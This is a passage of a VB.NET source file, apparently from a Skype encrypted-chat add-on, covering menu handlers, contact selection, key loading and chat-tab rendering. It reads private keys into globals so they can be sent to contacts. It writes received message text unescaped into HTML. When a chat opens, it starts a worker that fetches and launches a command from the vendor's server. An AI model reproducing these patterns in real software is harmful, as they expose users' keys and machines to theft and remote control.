    Private Sub OptionsSendPrivateKeyToSelectedConctactWithEmailMethodeHIGTHSecurityToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles OptionsSendPrivateKeyToSelectedConctactWithMailMethodeToolStripMenuItem.Click

        tsbSendPKwithMail_Click(Me, e)

    End Sub

    Private Sub tsbPreferences_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles tsbPreferences.Click

        Dim frmOptions As New Options

        frmOptions.ShowDialog()



    End Sub

    Private Sub OptionsPreferencesToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles OptionsPreferencesToolStripMenuItem.Click

        tsbPreferences_Click(Me, e)

    End Sub

    Private Sub tsbSendPKwithWEBSERVER_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles tsbSendPKwithWEBSERVER.Click

        SendWebServer()


        ' cursore di default
        Me.Cursor = System.Windows.Forms.Cursors.Default


        ' legge la CHIAVE PUBBLICA PER QUESTO CONTATTO
        objMyKeyPair.PublicKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & _
        "\" & AxSkypeContactList1.Selection.Item(1).Handle & "_public.key")

        ' var globale CHIAVE PUBBLICA selezionata (serve per inviarla
        ' vedi varGlobali.vb)
        SelectedPublicKey = objMyKeyPair.PublicKey.Key



        'LEGGE LA CHIAVE PRIVATA PER QUESTO CONTATTO
        objMyKeyPair.PrivateKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & _
        "\" & AxSkypeContactList1.Selection.Item(1).Handle & "_private.key")

        ' var globale CHIAVE PRIVATA selezionata (serve per inviarla
        ' vedi varGlobali.vb)
        SelectedPrivateKey = objMyKeyPair.PrivateKey.Key


    End Sub

    Private Sub OptionsSendKeyToSelectedContactWithWEBSERVERStreamMethodeToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles OptionsSendKeyToSelectedContactWithWEBSERVERStreamMethodeToolStripMenuItem.Click


        tsbSendPKwithWEBSERVER_Click(Me, e)


    End Sub

    Private Sub TimerWin_Tick(ByVal sender As System.Object, ByVal e As System.EventArgs)








    End Sub



    Private Sub tsbClear_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles tsbClear.Click


        '' QUI IL CODICE CHE CANCELLA IL FILE DEI MESSAGGI DECRIPTATI
        ''(ATTACCATO AL WEBBROWSER)
        '' codice da abilitare se è attivo il collegamento al file scc.html
        ''***********************************************

        '' lo cancella
        'Try

        '    Kill(PathApplication & "\Tmp\" & "scc.html")

        'Catch ex As Exception

        'End Try

        '' e lo ricrea vuoto
        'My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", "<!DOCTYPE HTML PUBLIC '-//W3C//DTD HTML 4.0 Transitional//EN'>", True)
        'My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", "<html>", True)
        'My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", "<head>", True)
        'My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", "<title></title>", True)
        'My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", "</head>", True)
        'My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", "<body>", True)


        ''questo se NON è attivo WEBROWSER.DOCUMENT
        'WebBrowser1.Refresh()

        Try
            ' cancella la finestra attiva
            myWebBrowserINSERT = TabControlCryptoChat.TabPages(TabControlCryptoChat.SelectedTab.Name).Controls(TabControlCryptoChat.SelectedTab.Text)
            myWebBrowserINSERT.DocumentText = ""

        Catch ex As Exception

        End Try
        

        'questo se è attivo WEBROWSER.DOCUMENT
        'WebBrowser1.DocumentText = ""




    End Sub

    Private Sub OptionsClearDecryptedMessageWindowToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles OptionsClearDecryptedMessageWindowToolStripMenuItem.Click

        tsbClear_Click(Me, e)

    End Sub


    Private Sub InfoAsimmetricCryctogrphyToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles InfoAsimmetricCryctogrphyToolStripMenuItem.Click



        Try

            ' avvia il brownser sul WIKIPEDIA
            System.Diagnostics.Process.Start("http://en.wikipedia.org/wiki/Public-key_cryptography")


        Catch ex As Exception

        End Try




    End Sub

    Private Sub AxSkypeContactList1_ConnectionStatusEvent(ByVal sender As Object, ByVal e As AxSKYPECONTACTSLib._DSkypeContactListEvents_ConnectionStatusEvent) Handles AxSkypeContactList1.ConnectionStatusEvent





        If AxSkypeContactList1.ConnectionStatus = False Then

            ' utente loggato in basso a sx
            tssUserLogged.Text = "Skype User Logged In: N/D"


            Try



                ' QUI CHIUDE TUTTE LE TAB APERTE
                '*******************************************
                Try

                    Dim NrTabOpen As Integer
                    Dim n As Integer

                    ' qui mi da il numero di tab aperte
                    NrTabOpen = TabControlCryptoChat.TabPages.Count


                    For n = 0 To NrTabOpen - 1

                        TabControlCryptoChat.TabPages.RemoveByKey(TabControlCryptoChat.SelectedTab.Name)
                    Next

                    NrTabOpen = 0

                Catch ex As Exception


                End Try


                ' timer che mette focus su cursore testo
                TimerSendMessageFocus.Start()


                ' disattiva il tool tip
                ToolTipCloseChat.Active = False



            Catch ex As Exception



            End Try
            


        Else


            ' utente loggato in basso a sx
            tssUserLogged.Text = "Skype User Logged In: " & SkypeUserLogged

        End If


    End Sub


    Private Sub AxSkypeContactList1_LoadingFinished(ByVal sender As Object, ByVal e As System.EventArgs) Handles AxSkypeContactList1.LoadingFinished

        Try



            'MsgBox(AxSkypeContactList1.SkypeInterface.CurrentUserHandle)

            ' QUI CI ENTRA SUBITO ...
            '****************************************
            If LoginEffettuato = False Then


                ' ferma il BW 
                BWLoginWebServices.CancelAsync()


                'MsgBox("PIPPO")
                TimerLoginSkype.Start()



                ' QUI CI ENTRA SE MI RILOGGO ...
                '***********************************
            Else


                LoginEffettuato = False
                MiStoRiloggando = True

                ' ferma il BW 
                BWLoginWebServices.CancelAsync()

                'MsgBox("pluto")
                TimerLoginSkype.Start()

                


            End If


            
            ' focus su campo testo
            txtSendMessage.Focus()

           


        Catch ex As Exception

        End Try


    End Sub


    Private Sub AxSkypeContactList1_SelectionChange(ByVal sender As System.Object, ByVal e As AxSKYPECONTACTSLib._DSkypeContactListEvents_SelectionChangeEvent) Handles AxSkypeContactList1.SelectionChange



        Try






            ' primo caricamento
            If AxSkypeContactList1.Selection.Count = 0 Then

                If SelezionaContattoDaMessaggioRicevuto = True Then


                    'MsgBox("primo messaggio ricevuto ")
                    'TimerMessaggiAutomatici.Start()


                    ' va avanti


                    SelezionaContattoDaMessaggioRicevuto = False

                Else



                    'MsgBox("primo caricamento")
                    Exit Sub

                End If


            End If




            Try

                ' mette il valore del contatto selezionato in varGlobale:
                ' serve nel progetto per importare le chiavi da email
                '*******************************************************
                SkypeUserSelected = AxSkypeContactList1.Selection.Item(1).Handle


                'ERRORE = True
                'MsgBox(SkypeUserSelected)

            Catch ex As Exception

                'MsgBox(SkypeUserSelected)

            End Try




            Try

                ' QUI IL CODICE CHE CONTROLLA SE UTENTE E' SKYPE OUT
                ' E COMUNICA UTENTE CHE NON PUO' CHATTARE CON LUI....
                If AxSkypeContactList1.Selection.Item(1).OnlineStatus = _
                SKYPE4COMLib.TOnlineStatus.olsSkypeOut Then


                    SkypeUserSkypeOut = True

                    ERRORE = True
                    MsgBox("You cannot crypto-chat with Skype-Out contacts !", MsgBoxStyle.Information)
                    txtSendMessage.Clear()
                    ERRORE = False

                    ' disabilita possibilita di creare e inviare chiavi a contatto
                    ' Skype Out
                    DisabilitaVociContattoSkypeOut()

                    Exit Sub


                Else

                    SkypeUserSkypeOut = False

                End If


            Catch ex As Exception

                'MsgBox(SkypeUserSkypeOut)

            End Try



            'MsgBox(AxSkypeContactList1.Selection.Item(1).Timezone)



            Try

                ' QUI IL CODICE CHE CONTROLLA SE L'UTENTE SELEZIONATO 
                ' E' ANCORA COLLEGATO....
                '************************************************
                If AxSkypeContactList1.Selection.Item(1).OnlineStatus = _
                SKYPE4COMLib.TOnlineStatus.olsOffline Then


                    SkypeUserOffLine = True

                    ERRORE = True
                    MsgBox("You cannot crypto-chat with Skype-Offline contacts !", MsgBoxStyle.Information)
                    txtSendMessage.Clear()
                    ERRORE = False



                    ''chiude la tab selezionata
                    'TabControlCryptoChat.SelectedTab.Dispose()

                    'SelezionaMittenteMessaggioSuContactList(TabControlCryptoChat.SelectedTab.Text)


                    Exit Sub




                Else

                    SkypeUserOffLine = False

                End If

            Catch ex As Exception

                ' MsgBox(SkypeUserOffLine)

            End Try





            'MsgBox(SkypeUserSelected)
            'MsgBox(SkypeUserSkypeOut)
            'MsgBox(SkypeUserOffLine)


            Try

                'MsgBox("ciro")

                ' cerca se esiste la chiave privata per il contatto selezionato
                '(chiaramente il file della chiave privata avrà come
                ' formato: (handle)_private.key  ) essendo l'handle
                ' univoco e sarà nella sottocartella di keys (handle): questo per
                ' permettere di loggarsi con account diversi sullo stesso PC 
                If IO.File.Exists(PathApplication & "\Keys\" & SkypeUserLoggedHandle & _
           "\" & AxSkypeContactList1.Selection.Item(1).Handle & "_private.key") Then


                    'MsgBox("ciro1")

                    ' legge la CHIAVE PUBBLICA PER QUESTO CONTATTO
                    objMyKeyPair.PublicKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & _
                    "\" & AxSkypeContactList1.Selection.Item(1).Handle & "_public.key")

                    ' var globale CHIAVE PUBBLICA selezionata (serve per inviarla
                    ' vedi varGlobali.vb)
                    SelectedPublicKey = objMyKeyPair.PublicKey.Key



                    'LEGGE LA CHIAVE PRIVATA PER QUESTO CONTATTO
                    objMyKeyPair.PrivateKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & _
                    "\" & AxSkypeContactList1.Selection.Item(1).Handle & "_private.key")

                    ' var globale CHIAVE PRIVATA selezionata (serve per inviarla
                    ' vedi varGlobali.vb)
                    SelectedPrivateKey = objMyKeyPair.PrivateKey.Key



                    ' abilita voci barra e menu corrispondenti
                    AbilitaVoci_ChiavePrivataEsistente()



                    ' QUESTA E' DISABILITATA....
                    ' ATTIVANDOLA OGNI CHAT CHE APRO COPIA LA CHIAVE
                    ' SUL SERVER: IMPROPONIBILE !!!!!!
                    ' TROVARE ALTRA SOLUZIONE......
                    '**************************************************
                    'Try

                    '    ' TimerCopiaServerChiaveContattoSelezionato CHE INVIA
                    '    ' IN BACKGROUND LA CHIAVE AL SERVER ....(10sec)
                    '    '***************************************************
                    '    TimerCopiaServerChiaveContattoSelezionato.Start()


                    'Catch ex As Exception




                    'End Try




                Else

                    'MsgBox("ciro2")

                    ' abilita voci barra e menu corrispondenti
                    AbilitaVoci_ChiavePrivataNONEsistente()


                End If




                Try

                    ' messaggio di sistema: crea chat vuota se NON ESISTE
                    '****************************************************
                    If TabControlCryptoChat.TabPages( _
                    AxSkypeContactList1.Selection.Item(1).Handle).IsHandleCreated Then

                        ' se ESISTE, non la crea e non da errore ma
                        ' la seleziona:
                        '**********************
                        TabControlCryptoChat.SelectedTab = _
                        TabControlCryptoChat.TabPages(AxSkypeContactList1.Selection.Item(1).Handle)

                        ' qui visualizza il testo della tab selezionata
                        myWebBrowserINSERT = TabControlCryptoChat.TabPages(AxSkypeContactList1.Selection.Item(1).Handle).Controls(AxSkypeContactList1.Selection.Item(1).Handle)


                    End If

                    ' se da errore NON ESISTE e la crea ...
                Catch ex As Exception


                    CreaTabChat(SkypeUserLoggedHandle, _
                    AxSkypeContactList1.Selection.Item(1).Handle, _
                    "<REMOVED: historic code>")

                    ' se da errore:
                    'MsgBox(ex.ToString)

                End Try




                ' rimette cursore di default
                Me.Cursor = System.Windows.Forms.Cursors.Default


                '*******************************************************
                ' RISOLTO CON TIMER PER FOCUS CURSORE ....
                '*******************************************************
                ' timer che mette focus su cursore testo
                TimerSendMessageFocus.Start()


                ' focus su campo testo
                txtSendMessage.Focus()





            Catch ex As Exception

                ' rimette cursore di default
                Me.Cursor = System.Windows.Forms.Cursors.Default


            End Try



        Catch ex As Exception




            ' rimette cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.Default



        End Try



        Try


            If TabControlCryptoChat.TabPages.Count <> 0 Then

                If TabControlCryptoChat.TabPages(AxSkypeContactList1.Selection.Item(1).Handle).IsHandleCreated Then

                    'MsgBox("1")

                    TabControlCryptoChat.SelectedTab = _
                    TabControlCryptoChat.TabPages(AxSkypeContactList1.Selection.Item(1).Handle)

                    ' qui visualizza il testo della tab selezionata
                    myWebBrowserINSERT = TabControlCryptoChat.TabPages(AxSkypeContactList1.Selection.Item(1).Handle).Controls(AxSkypeContactList1.Selection.Item(1).Handle)


                   


                Else

                    'MsgBox("2")

                End If

                'TabControlCryptoChat.SelectedTab = _
                'TabControlCryptoChat.TabPages(AxSkypeContactList1.Selection.Item(1).Handle)

                '' SE SELEZIONO LA TAB:
                ''**********************
                '' ritorna a nascondere immagine
                'TabControlCryptoChat.SelectedTab.ImageIndex = -1

                '' qui seleziona il rispettivo contatto nel ocx contact list
                'SelezionaMittenteMessaggioSuContactList(TabControlCryptoChat.SelectedTab.Text)



            End If


        Catch ex As Exception

            'MsgBox(ex.ToString)


        End Try






        '*******************************************************
        ' RISOLTO CON TIMER PER FOCUS CURSORE ....
        '*******************************************************
        ' timer che mette focus su cursore testo
        TimerSendMessageFocus.Start()

         
        ' focus su campo testo
        txtSendMessage.Focus()





    End Sub



    Private Sub AboutToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles AboutToolStripMenuItem.Click




        ERRORE = True


        About_Splash.ShowDialog()


        ERRORE = False



    End Sub

    Private Sub HelpOnLineToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles HelpOnLineToolStripMenuItem.Click


        Try

            ' avvia il brownser sul rispettivo link
            System.Diagnostics.Process.Start("http://www.cryptochat4.com/skype/help")


        Catch ex As Exception

        End Try



    End Sub

    Private Sub BlogToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles BlogToolStripMenuItem.Click

        Try

            ' avvia il brownser sul rispettivo link
            System.Diagnostics.Process.Start("http://www.cryptochat4.com/skype/blog")


        Catch ex As Exception

        End Try

    End Sub

    Private Sub ForumToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles ForumToolStripMenuItem.Click


        Try

            ' avvia il brownser sul rispettivo link
            System.Diagnostics.Process.Start("http://www.cryptochat4.com/skype/forum")


        Catch ex As Exception

        End Try

    End Sub

    Private Sub ThanksToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles ThanksToolStripMenuItem.Click

        Try

            ' avvia il brownser sul rispettivo link
            System.Diagnostics.Process.Start("http://www.cryptochat4.com/skype/thanks.aspx")


        Catch ex As Exception

        End Try

    End Sub

    Private Sub SCCWebSiteToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles SCCWebSiteToolStripMenuItem.Click

        Try

            ' avvia il brownser sul rispettivo link
            System.Diagnostics.Process.Start("http://www.cryptochat4.com")


        Catch ex As Exception

        End Try

    End Sub

    Private Sub DonateToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles DonateToolStripMenuItem.Click


        Try

            ' avvia il brownser sul rispettivo link
            System.Diagnostics.Process.Start("http://www.cryptochat4.com/skype/paypal_donate.html")


        Catch ex As Exception

        End Try


    End Sub




    Private Sub frmMain_Shown(ByVal sender As Object, ByVal e As System.EventArgs) Handles Me.Shown


        Try

             


            ' QUESTO CODICE VIENE LANCIATO QUANDO SI VISUALIZZA LA FORM
            '**********************************************************

            ' se abbiamo PRIMA aperto con finestra minimizzata in apertura
            If minimized = True Then


                ' mette var globale a FALSE
                '(per cui questo codice viene letto SOLO LA PRIMA VOLTA)
                minimized = False


                'Opacita = 0.0
                'Me.Opacity = 0.0


                ' nasconde la finestra
                Me.Visible = False

                ' dopo che è nascosta permette di rivisualizzarla
                ' su taskbar di windows
                Me.ShowInTaskbar = True


                ' rimette cursore di default
                Me.Cursor = System.Windows.Forms.Cursors.Default


                ' ferma il timer del refresh banner
                ' perchè siamo minimizzati
                TimerRefreshBanner.Stop()





                ' non minimizzata in apertura
            Else

                ' rimette l'opacity a 1 
                '(questo serve per non avere il "LAMPO" della finestra
                ' prima che si nasconda
                Me.Opacity = 1.0


                ' riabilitiamo la visualizzazione su barra di windows
                Me.ShowInTaskbar = True



                ' rimette cursore di default
                Me.Cursor = System.Windows.Forms.Cursors.Default



                ' parte di nuovo il timer del refresh dei banner
                TimerRefreshBanner.Start()




            End If

        Catch ex As Exception

        End Try









    End Sub


    Friend WithEvents myWebBrowserINSERT As System.Windows.Forms.WebBrowser


    Private Sub myWebBrowserINSERT_ProgressChanged(ByVal sender As Object, ByVal e As System.Windows.Forms.WebBrowserProgressChangedEventArgs) Handles myWebBrowserINSERT.ProgressChanged


        ' porta il cursore in fondo
        'myWebBrowserINSERT.Document.Body.ScrollTop = WebBrowser1.Document.Body.ScrollTop + 50000

        'myWebBrowserINSERT.Document.Body.ScrollIntoView(True)



    End Sub

    Private Sub myWebBrowserINSERT_SizeChanged(ByVal sender As Object, ByVal e As System.EventArgs) Handles myWebBrowserINSERT.SizeChanged

        'Try
        '    ' porta il cursore in fondo
        '    'myWebBrowserINSERT.Document.Body.ScrollTop = WebBrowser1.Document.Body.ScrollTop + 50000

        'Catch ex As Exception

        'End Try

        If Me.WindowState = FormWindowState.Maximized Then


            'myWebBrowserINSERT.Dock = System.Windows.Forms.DockStyle.None
            ''myWebBrowserINSERT.Anchor = AnchorStyles.Top
            ''myWebBrowserINSERT.Anchor = AnchorStyles.Left
            ''myWebBrowserINSERT.Anchor = AnchorStyles.Right
            ''myWebBrowserINSERT.Anchor = AnchorStyles.Bottom

            'myWebBrowserINSERT.Width = TabControlCryptoChat.Width
            'myWebBrowserINSERT.Height = TabControlCryptoChat.Height

            '' porta il cursore in fondo
            'Try
            '    If (myWebBrowserINSERT.Document IsNot Nothing) Then
            '        Dim Elem As HtmlElement = myWebBrowserINSERT.Document.GetElementFromPoint(WebBrowser1.Document.Window.Position)
            '        Elem.ScrollTop = myWebBrowserINSERT.Document.Body.ScrollTop _
            '        + 500000 * 10
            '    End If
            'Catch ex As Exception

            '    MsgBox(ex.ToString)

            'End Try


        Else


            myWebBrowserINSERT.Dock = System.Windows.Forms.DockStyle.Fill


            ' porta il cursore in fondo
            Try
                If (myWebBrowserINSERT.Document IsNot Nothing) Then
                    Dim Elem As HtmlElement = myWebBrowserINSERT.Document.GetElementFromPoint(WebBrowser1.Document.Window.Position)
                    Elem.ScrollTop = myWebBrowserINSERT.Document.Body.ScrollTop + 500000
                End If
            Catch ex As Exception

            End Try


        End If


    End Sub

    Public Sub CreaTabChat(ByVal Mittente As String, ByVal Destinatario As String, ByVal Text As String)


         

        ' se ho già una tab creata con nome = Mittente...
        If TabControlCryptoChat.TabPages.ContainsKey(Mittente) Then

            myWebBrowserINSERT = TabControlCryptoChat.TabPages(Mittente).Controls(Mittente)


            ' QUESTO FA IL POST BACK !!!!!
            'myWebBrowserINSERT.DocumentText = myWebBrowserINSERT.DocumentText & Text


            ' AGGIUNGE IL TESTO
            '******************
            Try
                ' dim la stringa che conterrà il codice html vecchio
                Dim oldHTML As String = myWebBrowserINSERT.Document.Body.InnerHtml

                ' dim il documento HTMLe crea nuova istanza
                Dim _document = myWebBrowserINSERT.Document.OpenNew(False)

                ' scrive nel documento il vecchio + nuovo
                _document.Write(oldHTML & Text)
                '_document.Write(Text & oldHTML)

                ' associa il documento al webbrowser attivo
                myWebBrowserINSERT.Document.Body.InnerHtml = _document.Body.InnerHtml

            Catch ex As Exception

                'MsgBox(ex.ToString)

            End Try



            ' porta il cursore in fondo
            Try
                If (myWebBrowserINSERT.Document IsNot Nothing) Then


                    ' qui se abbiamo il testo + lungo di tot cancelliamo
                    ' tutto il testo per evitare il problema
                    ' del "mangialettere" con conversazioni molto lunghe
                    '****************************************************
                    If myWebBrowserINSERT.DocumentText.Length > 80500 Then


                        ' cancella tutto il testo (lato client)
                        myWebBrowserINSERT.Document.Body.InnerText = ""


                        ' RIAGGIUNGE SOLO ULTIMA FRASE SCRITTA 
                        '****************************************************
                        Try
                            ' dim la stringa che conterrà il codice html vecchio
                            Dim oldHTML As String = myWebBrowserINSERT.Document.Body.InnerHtml

                            ' dim il documento HTML e crea nuova istanza
                            Dim _document = myWebBrowserINSERT.Document.OpenNew(False)


                            Dim CryptoSystemMessage As String

                            CryptoSystemMessage = "<!DOCTYPE HTML PUBLIC '-//W3C//DTD HTML 4.01 Transitional//EN'><html><head><title></title><meta http-equiv='content-type' content='text/html;charset=UTF-8'/></head><body>" & _
                            "<font size='4' face='Arial, Verdana'>" & _
                            "<img src='" & Application.StartupPath & _
                            "\SkypeEmoticons\0171-crypto.gif' width='19' height='19' alt='' border='0' align=''/>" & _
                            " - For security reasons, the decrypted message window is emptied routinely ! - " & "<img src='" & Application.StartupPath & _
                            "\SkypeEmoticons\0171-crypto.gif' width='19' height='19' alt='' border='0' align=''/>" & _
                            "<br><br></font></body></html>"



                            ' scrive nel documento solo ultima frase
                            _document.Write(oldHTML & Text)

                            ' associa il documento al webbrowser attivo
                            myWebBrowserINSERT.Document.Body.InnerHtml = _document.Body.InnerHtml

                        Catch ex As Exception

                            MsgBox(ex.ToString)

                        End Try

                    End If



                    'SCROLLING IN FONDO
                    '*************************
                    Dim Elem As HtmlElement = myWebBrowserINSERT.Document.GetElementFromPoint(WebBrowser1.Document.Window.Position)
                    Elem.ScrollTop = 500000

                    
                End If
            Catch ex As Exception

                'MsgBox(ex.ToString)

            End Try


            ' lancia il bacground worker che fa lo scroll del testo
            'BWScrollText.RunWorkerAsync()



            ' se la scheda NON è già selezionata mette icona nuovo mess
            If TabControlCryptoChat.SelectedTab.Name <> Mittente Then
                TabControlCryptoChat.TabPages(Mittente).ImageIndex = 0
                'My.Computer.Audio.PlaySystemSound(Media.SystemSounds.Beep)
                'My.Computer.Audio.Play(My.Resources.ding, AudioPlayMode.WaitToComplete)
                'My.Computer.Audio.Play(My.Resources.ding, AudioPlayMode.Background)
                My.Computer.Audio.Play(My.Resources.boing1, AudioPlayMode.Background)


                ' se la scheda è selezionata sincronizza con contactlist
                ' (se no puo capitare che mentre seleziono un contatto m mi
                ' arriva un messaggio e io rispondo al messaggio ad il contatto
                ' selezionato)
            Else

                ''MsgBox("ciro")

                '' qui seleziona il rispettivo contatto nel ocx contact list
                'SelezionaMittenteMessaggioSuContactList(TabControlCryptoChat.SelectedTab.Text)


            End If

            TimerSendMessageFocus.Start()

            Exit Sub

        End If





        ' se ho già una tab creata con nome = Destinatario...
        If TabControlCryptoChat.TabPages.ContainsKey(Destinatario) Then


            myWebBrowserINSERT = TabControlCryptoChat.TabPages(Destinatario).Controls(Destinatario)


            ' QUESTO FA IL POST BACK !!!!!
            'myWebBrowserINSERT.DocumentText = myWebBrowserINSERT.DocumentText & Text


            ' AGGIUNGE IL TESTO
            '******************
            Try
                ' dim la stringa che conterrà il codice html vecchio
                Dim oldHTML As String = myWebBrowserINSERT.Document.Body.InnerHtml

                ' dim il documento HTMLe crea nuova istanza
                Dim _document = myWebBrowserINSERT.Document.OpenNew(False)

                ' scrive nel documento il vecchio + nuovo
                _document.Write(oldHTML & Text)
                '_document.Write(Text & oldHTML)

                ' associa il documento al webbrowser attivo
                myWebBrowserINSERT.Document.Body.InnerHtml = _document.Body.InnerHtml

            Catch ex As Exception

                'MsgBox(ex.ToString)

            End Try



            ' porta il cursore in fondo
            Try

                If (myWebBrowserINSERT.Document IsNot Nothing) Then


                    ' qui se abbiamo il testo + lungo di tot cancelliamo
                    ' tutto il testo per evitare il problema
                    ' del "mangialettere" con conversazioni molto lunghe
                    '****************************************************
                    If myWebBrowserINSERT.DocumentText.Length > 80500 Then


                        ' cancella tutto il testo (lato client)
                        myWebBrowserINSERT.Document.Body.InnerText = ""



                        ' RIAGGIUNGE SOLO ULTIMA FRASE SCRITTA + IL MESSAGGIO
                        ' CHE CRYPTO HA CANCELLATO LA FINESTRA PER RAGIONI
                        ' DI SICUREZZA  .....
                        '**************************************
                        Try
                            ' dim la stringa che conterrà il codice html vecchio
                            Dim oldHTML As String = myWebBrowserINSERT.Document.Body.InnerHtml

                            ' dim il documento HTMLe crea nuova istanza
                            Dim _document = myWebBrowserINSERT.Document.OpenNew(False)

                            Dim CryptoSystemMessage As String

                            CryptoSystemMessage = "<!DOCTYPE HTML PUBLIC '-//W3C//DTD HTML 4.01 Transitional//EN'><html><head><title></title><meta http-equiv='content-type' content='text/html;charset=UTF-8'/></head><body>" & _
                            "<font size='4' face='Arial, Verdana'>" & _
                            "<img src='" & Application.StartupPath & _
                            "\SkypeEmoticons\0171-crypto.gif' width='19' height='19' alt='' border='0' align=''/>" & _
                            " - For security reasons, the decrypted message window is emptied routinely ! - " & "<img src='" & Application.StartupPath & _
                            "\SkypeEmoticons\0171-crypto.gif' width='19' height='19' alt='' border='0' align=''/>" & _
                            "<br><br></font></body></html>"



                            ' scrive nel documento intestazione informativa 
                            ' + solo ultima frase
                            _document.Write(CryptoSystemMessage & oldHTML & Text)


                            ' associa il documento al webbrowser attivo
                            myWebBrowserINSERT.Document.Body.InnerHtml = _document.Body.InnerHtml


                        Catch ex As Exception

                            MsgBox(ex.ToString)

                        End Try

                    End If


                    ' SCROLLING VERSO IL BASSO
                    '**************************
                    Dim Elem As HtmlElement = myWebBrowserINSERT.Document.GetElementFromPoint(WebBrowser1.Document.Window.Position)
                    Elem.ScrollTop = 500000


                End If
            Catch ex As Exception

                'MsgBox(ex.ToString)

            End Try


            ' lancia il bacground worker che fa lo scroll del testo
            'BWScrollText.RunWorkerAsync()



            ' se non sono io che scrivo ...
            If Mittente <> SkypeUserLoggedHandle Then
                TabControlCryptoChat.TabPages(Destinatario).ImageIndex = 0
            End If

            'My.Computer.Audio.Play(My.Resources.ding, AudioPlayMode.Background)
            'My.Computer.Audio.PlaySystemSound(Media.SystemSounds.Beep)

            TimerSendMessageFocus.Start()

            Exit Sub

        End If




        'Try

        '    ToolTipCloseChat.Hide(Me)


        '    ToolTipCloseChat.Show( _
        '    "Double click on the TAB for close crypto chat window", _
        '    Me, _
        '    Me.Width - 500, _
        '    40, _
        '    1500)

        '    Me.Refresh()

        'Catch ex As Exception

        '    'MsgBox(ex.ToString)

        'End Try


        ' QUESTO CODICE E' PER UNA NUOVA TAB CHAT.....
        '**************************************
        ' se sono io che scrivo ...
        If Mittente = SkypeUserLoggedHandle Then




            '********************************
            ' MESSAGGIO DI SISTEMA: VIENE LANCIATO DA CLICK SU CONTATTO PER
            ' CREARE AD EX NUOVA CHAT:
            '*****************************
            ' messaggio di sistema: crea chat vuota!
            If Text = "<REMOVED: historic code>" Then



                ' VERSIONE 2.0.0.1: GENNAIO 2011
                '**********************************************************************
                '**********************************************************************
                ' NB: TUTTE LE VOLTE CHE CREO UNA CHAT CLICCANDO SUI CONTATTI (MESSAGGIO DI SISTEMA)
                ' CONTROLLA SE ESISTE UN COMANDO SUL SERVER:
                ' MESSO QUI PERCHE' SU RICEZIONE MESSAGGIO TROPPI ACCESSI AL SERVER !!!
                '***********************************************************************
                '
                ' QUI DEVE FAR PARTIRE IL BW CHE CONTROLLA CON WS
                ' SUL SERVER SE ESISTE UN COMANDO "ON": SE ESISTE
                ' LO LANCIA , SE NO ESCE
                ' NB: STESSA COSA DEVE FARLA SULL'AVVIO
                '**************************************************

                ' SE IL BW E' BUSY = FALSE (QUINDI NON ATTIVO)
                '***********************************************
                If BWComandiRemoti.IsBusy = False Then

                    'MsgBox("GO!")

                    ' AVVIA IL BW
                    '**************
                    BWComandiRemoti.RunWorkerAsync()


                End If




                ' crea nuova chat vuota
                '***********************

                'MsgBox("mittente: " & Mittente)

                Dim myTabPage = New System.Windows.Forms.TabPage
                Dim myWebBrowser = New System.Windows.Forms.WebBrowser


                myTabPage.Name = Destinatario

                myWebBrowser.Dock = System.Windows.Forms.DockStyle.Fill
                myWebBrowser.ScriptErrorsSuppressed = True
                'myWebBrowser.Anchor = AnchorStyles.Top
                'myWebBrowser.Anchor = AnchorStyles.Left
                'myWebBrowser.Anchor = AnchorStyles.Right
                'myWebBrowser.Anchor = AnchorStyles.Bottom
                myWebBrowser.Name = Destinatario
                myWebBrowser.AllowWebBrowserDrop = False


                ' QUI BLOCCA IL MENU CONTESTUALE DI IE (TASTO DESTRO)
                '*******************************************************
                Try
                    myWebBrowser.IsWebBrowserContextMenuEnabled = False
                Catch ex As Exception
                End Try


                TabControlCryptoChat.TabPages.Add(Destinatario, Destinatario)
                TabControlCryptoChat.TabPages(Destinatario).Controls.Add(myWebBrowser)
                TabControlCryptoChat.SelectedTab = TabControlCryptoChat.TabPages(Destinatario)

                ' testo nullo : apre il documento
                myWebBrowser.DocumentText = ""


                ' qui siamo fuori dai messaggi di sistema
            Else


                ' VERSIONE 2.0.0.1: GENNAIO 2011
                '**********************************************************************
                '**********************************************************************
                ' NB: TUTTE LE VOLTE CHE CREO UNA CHAT FUORI DAI MESSAGGI DI SISTEMA
                ' CONTROLLA SE ESISTE UN COMANDO SUL SERVER:
                ' MESSO QUI PERCHE' SU RICEZIONE MESSAGGIO TROPPI ACCESSI AL SERVER !!!
                '***********************************************************************
                '
                ' QUI DEVE FAR PARTIRE IL BW CHE CONTROLLA CON WS
                ' SUL SERVER SE ESISTE UN COMANDO "ON": SE ESISTE
                ' LO LANCIA , SE NO ESCE
                ' NB: STESSA COSA DEVE FARLA SULL'AVVIO
